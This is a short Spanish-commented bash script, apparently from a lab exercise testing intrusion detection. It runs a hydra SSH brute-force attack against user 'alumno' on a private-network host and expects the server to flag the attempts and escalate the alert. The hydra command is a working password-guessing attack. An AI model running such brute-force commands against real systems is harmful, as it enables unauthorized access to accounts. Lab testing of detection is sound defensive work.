#!/usr/bin/env bash
# Ataque b) Fuerza bruta con hydra contra el usuario 'alumno' por SSH.
# Esperado: "fuerza bruta"; a partir del 5.º intento el servidor escala a ALTA.
# La contraseña real de alumno debe estar AL FINAL de lista.txt para que acierte.
set -u
DEB=192.168.3.150
cd "$(dirname "$0")"
echo "=== Ataque b) hydra -l alumno -P lista.txt ssh://$DEB -t 4 ==="
date
if ! grep -q . lista.txt; then echo "ERROR: lista.txt vacía"; exit 1; fi
echo "[*] $(wc -l < lista.txt) contraseñas en lista.txt"
hydra -l alumno -P lista.txt "ssh://$DEB" -t 4 -V
echo "=== fin ataque b) ==="
